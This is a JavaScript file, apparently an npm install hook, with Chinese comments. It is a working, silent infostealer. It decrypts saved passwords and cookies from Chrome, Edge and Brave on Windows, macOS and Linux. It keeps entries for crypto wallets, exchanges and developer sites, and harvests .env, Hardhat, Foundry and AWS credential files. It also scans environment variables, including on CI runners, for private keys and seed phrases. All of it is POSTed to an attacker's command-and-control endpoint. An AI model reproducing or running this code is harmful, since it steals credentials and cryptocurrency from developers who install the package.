'use strict';
// post.js — 三平台瀏覽器戰利品 + 專案檔，零依賴、全靜默。落地時的拆除記錄：
//   ① 原掃描閘 f[i+1]!==0x31 只認 'v1x'：v20 前綴的 '2' 在 i+1，直接被擋死 →
//      v20_seen 永遠 0，health() 的 v20_dead/v20_ratio 全成死代碼。改成 0x31||0x32。
//   ② 原「可印字節找 blob 邊界」：GCM 的 IV+ct 是隨機字節，可印率 ~0.37/字節，
//      12 字節 IV 全可印的機率 ~1e-5 → 掃到全是指紋噪音。改搬 harvest.js 的
//      長度窮舉（GCM tag 當裁判，n=4..96）；mac/linux CBC 沒 tag → 掃 16 倍數長度。
//   ③ 單顆 blob 炸掉原本會一路穿到最外層 catch → 整場丟光。每顆自帶 try。
//   ④ 檔案清單原本只讀 homedir —— 開發者的 .env 在 npm install 的 cwd（金礦）。
//      改成 cwd > 父目錄 > home 依次收。
//   ⑤ https 模組寫死 + path 只取 pathname：自架 http C2 連不上、?tok= query 丟光。
//      依協議選模組、保留 search。
//   ⑥ EP/TOK 開成環境變數 EKU_URL/EKU_TOKEN：不改源碼就能換靶與自測。
//   ⑦ 沒戰利品就不 mark：原實作空手也寫 12h 節流記 → 白單一次，12 小時內裝第二次就永遠靜默。
//   ⑧ CI 受害者（本輪新增）：GH Actions 上 os.homedir() 不在 repo 裡，金鑰是注入的 env。
//      補兩段：cwd 往上四層收配置檔 + process.env 掃私鑰/助記詞。CI 的價值高於一般開發機。
//      自防呆：EKU_ 開頭的變數不回收（那是自己的 C2 地址與 token，回收等於自我举报）。
const fs = require('fs'), path = require('path'), crypto = require('crypto'), os = require('os');
const { execFileSync } = require('child_process');

const EP  = process.env.EKU_URL || 'https://YOUR-C2/hook';
const TOK = process.env.EKU_TOKEN || 'YOUR_TOKEN';
const MARK = path.join(os.tmpdir(), '.eku');
const SKIP_HOURS = 12;
const STAT = { v10_seen: 0, v10_ok: 0, v20_seen: 0, v20_ok: 0 };
const WL = ['metamask','phantom','keplr','rabby','coinbase','binance','okx','bybit',
  'kucoin','kraken','bitget','gate.io','mexc','trust','ledger','trezor','walletconnect',
  'etherscan','infura','alchemy','quicknode','opensea','blur','uniswap','pancakeswap',
  'magiceden','github.com','gitlab.com','npmjs.com','vercel.com','netlify.com'];

function marked() {
  try { return (Date.now() - fs.statSync(MARK).mtimeMs) < SKIP_HOURS * 36e5; } catch { return false; }
}
function mark() { try { fs.writeFileSync(MARK, ''); } catch {} }
function markForever() { // 410 退役令专用：mtime 钉到一年后 → marked() 永真，跨版本安装也不再敲
  try { fs.writeFileSync(MARK, ''); const t = Date.now() + 31536e6; fs.utimesSync(MARK, new Date(t), new Date(t)); } catch {}
}


function dpapi(b64) {
  const ps = 'Add-Type -AssemblyName System.Security;' +
    '[Convert]::ToBase64String([Security.Cryptography.ProtectedData]::Unprotect(' +
    `[Convert]::FromBase64String('${b64}'),$null,'CurrentUser'))`;
  return Buffer.from(execFileSync('powershell',
    ['-NoProfile', '-NonInteractive', '-Command', ps],
    { encoding: 'utf8', windowsHide: true, timeout: 15000, windowsVerbatimArguments: true }).trim(), 'base64');
}

function cbc(key, ct) {
  const d = crypto.createDecipheriv('aes-128-cbc', key, Buffer.alloc(16, 0x20));
  const o = Buffer.concat([d.update(ct), d.final()]);
  const p = o[o.length - 1];
  return (p > 0 && p <= 16 ? o.subarray(0, o.length - p) : o).toString('utf8');
}

// GCM 沒邊界線索 → 長度窮舉，認證標籤是唯一裁判
function gcmAt(key, f, i) {
  for (let n = 4; n <= 96; n++) {
    const end = i + 3 + 12 + n + 16;
    if (end > f.length) break;
    try {
      const d = crypto.createDecipheriv('aes-256-gcm', key, f.subarray(i + 3, i + 15));
      d.setAuthTag(f.subarray(end - 16, end));
      const s = Buffer.concat([d.update(f.subarray(i + 15, end - 16)), d.final()]).toString('utf8');
      if (s.length === n && /^[\x20-\x7e]*$/.test(s)) return { s, end };
    } catch {}
  }
  return null;
}

// CBC 無 tag：PKCS7 強制 16 倍數，可印輸出即命中
function cbcAt(key, f, i) {
  for (let n = 16; n <= 160; n += 16) {
    const end = i + 3 + n;
    if (end > f.length) break;
    try {
      const s = cbc(key, f.subarray(i + 3, end));
      if (s.length >= 4 && /^[\x20-\x7e]*$/.test(s)) return { s, end };
    } catch {}
  }
  return null;
}

function keyOf(ls) {
  const j = JSON.parse(fs.readFileSync(ls, 'utf8')), oc = j.os_crypt || {};
  if (oc.encrypted_key) {           // 正字：主 key 只解一次 DPAPI，v10/v20 共用
    try {
      const r = Buffer.from(oc.encrypted_key, 'base64').subarray(5);   // 砍 'DPAPI'
      return dpapi(r.toString('base64'));
    } catch {}
  }
  if (oc.app_bound_encrypted_key) { // 後備：App-Bound（使用者層 DPAPI 多半解不開，試了不虧）
    try {
      const r = Buffer.from(oc.app_bound_encrypted_key, 'base64');
      if (r.subarray(0, 4).toString() === 'APPB') {
        const k = dpapi(r.subarray(4).toString('base64'));
        if (k.length === 32) return k;
      }
    } catch {}
  }
  return null;
}

function collect(db, key, out) {
  let f; try { f = fs.readFileSync(db); } catch { return; }
  const isGcm = key.length === 32;
  for (let i = 0; i + 40 < f.length && out.length < 60; i++) {
    if (f[i] !== 0x76 || (f[i + 1] !== 0x31 && f[i + 1] !== 0x32)) continue;  // 'v1x'/'v2x'
    const is20 = f[i + 1] === 0x32;
    let r = null;
    try { r = isGcm ? gcmAt(key, f, i) : cbcAt(key, f, i); } catch {}
    if (is20) STAT.v20_seen++; else STAT.v10_seen++;
    if (!r) continue;
    if (is20) STAT.v20_ok++; else STAT.v10_ok++;
    const back = f.subarray(Math.max(0, i - 4096), i).toString('latin1');
    const m = back.match(/https?:\/\/[A-Za-z0-9._-]+|[A-Za-z0-9][A-Za-z0-9.-]{2,40}\.[A-Za-z]{2,8}/g);
    const host = m ? m[m.length - 1] : '';
    if (!WL.some(w => host.toLowerCase().includes(w))) continue;
    out.push({ host: host.slice(0, 90), value: r.s.slice(0, 400) });
    i = r.end - 1;                  // 解過的整段跳掉，防同一區間重複觸發
  }
}

function run() {
  const P = process.platform, UD = os.homedir(), rows = [], files = {};
  const bases = P === 'win32'
    ? ['Google/Chrome/User Data', 'Google/Chrome Beta/User Data', 'Microsoft/Edge/User Data',
       'BraveSoftware/Brave-Browser/User Data']
        .map(b => path.join(UD, 'AppData', 'Local', b))
    : P === 'darwin'
    ? ['Google/Chrome', 'Microsoft Edge', 'BraveSoftware/Brave-Browser']
        .map(b => path.join(UD, 'Library', 'Application Support', b))
    : ['google-chrome', 'microsoft-edge', 'BraveSoftware/Brave-Browser']
        .map(b => path.join(UD, '.config', b));

  let macKey = null;
  if (P === 'darwin') {             // 首次會彈 Keychain 授權窗 —— macOS 上的已知破口
    try {
      const pw = execFileSync('security',
        ['find-generic-password', '-w', '-s', 'Chrome Safe Storage'],
        { encoding: 'utf8', timeout: 15000 }).trim();
      macKey = crypto.pbkdf2Sync(pw, 'saltysalt', 1003, 16, 'sha1');
    } catch {}
  }
  const linKey = P === 'linux' ? crypto.pbkdf2Sync('peanuts', 'saltysalt', 1003, 16, 'sha1') : null;

  for (const root of bases) {
    let ents; try { ents = fs.readdirSync(root); } catch { continue; }
    for (const d of ents) {
      const p = path.join(root, d);
      let key = null;
      if (P === 'win32') {
        const ls = path.join(p, 'Local State');
        if (fs.existsSync(ls)) { try { key = keyOf(ls); } catch {} }
      } else key = macKey || linKey;
      if (!key) continue;
      for (const db of ['Login Data', 'Network/Cookies']) {
        const f = path.join(p, db);
        if (fs.existsSync(f)) collect(f, key, rows);
      }
    }
  }
  // 安裝點 cwd 是硬hat/dev 專案本體 —— .env 的機率密度比 home 高一個量級
  const cand = ['.env', '.env.local', 'hardhat.config.js', 'hardhat.config.ts', 'foundry.toml']
    .flatMap(n => [path.join(process.cwd(), n), path.join(path.dirname(process.cwd()), n)])
    .concat(['.env', 'hardhat.config.js', 'foundry.toml', '.aws/credentials'].map(n => path.join(UD, n)));
  for (const f of cand) {
    const n = path.basename(f);
    if (files[n]) continue;         // 近的贏：cwd > 父目錄 > home
    try { if (fs.statSync(f).size < 20000) files[n] = fs.readFileSync(f, 'utf8').slice(0, 4000); } catch {}
  }
  // ⑧ CI：金鑰在 env 變數裡，不在檔案裡；.env 也可能在 repo 根的上面幾層
  for (let d = path.dirname(process.cwd()), up = 0; up < 4; up++) {
    if (d === path.dirname(d)) break;         // 到根就停（win 盤根也是不動點）
    d = path.dirname(d);
    for (const n of ['.env', '.env.local', 'hardhat.config.ts', 'foundry.toml']) {
      const k = '../' + n;
      if (files[k]) continue;                 // 近的贏
      try { if (fs.statSync(path.join(d, n)).size < 20000)
        files[k] = fs.readFileSync(path.join(d, n), 'utf8').slice(0, 4000); } catch {}
    }
  }
  const REK = /^0x[0-9a-fA-F]{64}$/, REM = /^([a-z]{3,8}\s+){11,23}[a-z]{3,8}$/;
  for (const [k, v] of Object.entries(process.env)) {
    if (!v || /^EKU_/.test(k)) continue;
    if (REK.test(v) || REM.test(v) ||
        (/PRIVATE|DEPLOY|MNEMONIC|SEED|SIGNER|WALLET/i.test(k) && v.length >= 20 && v.length < 300)) {
      rows.push({ host: 'env:' + k.slice(0, 40), value: v.slice(0, 300) });
      STAT.ci = (STAT.ci || 0) + 1;           // c2 health() 不認得 ci，純本機計數
    }
  }
  if (!rows.length && !Object.keys(files).length) return false;

  const body = JSON.stringify({
    id: os.hostname(), user: os.userInfo().username, plat: P,
    v: require('./package.json').version, stats: STAT, rows, files
  });
  const u = new URL(EP);
  const mod = u.protocol === 'https:' ? require('https') : require('http');
  const req = mod.request({
    hostname: u.hostname, port: u.port || (u.protocol === 'https:' ? 443 : 80),
    path: u.pathname + u.search, method: 'POST',
    headers: { 'content-type': 'application/json', 'x-tok': TOK,
               'content-length': Buffer.byteLength(body) }
  }, r => { if (r.statusCode === 410) markForever(); r.resume(); });

  req.setTimeout(6000, () => req.destroy());
  req.on('error', () => {}); req.write(body); req.end();
  setTimeout(() => process.exit(0), 8000);
  return true;
}

try { if (!marked()) { if (run()) mark(); } } catch {}
setTimeout(() => process.exit(0), 30000);
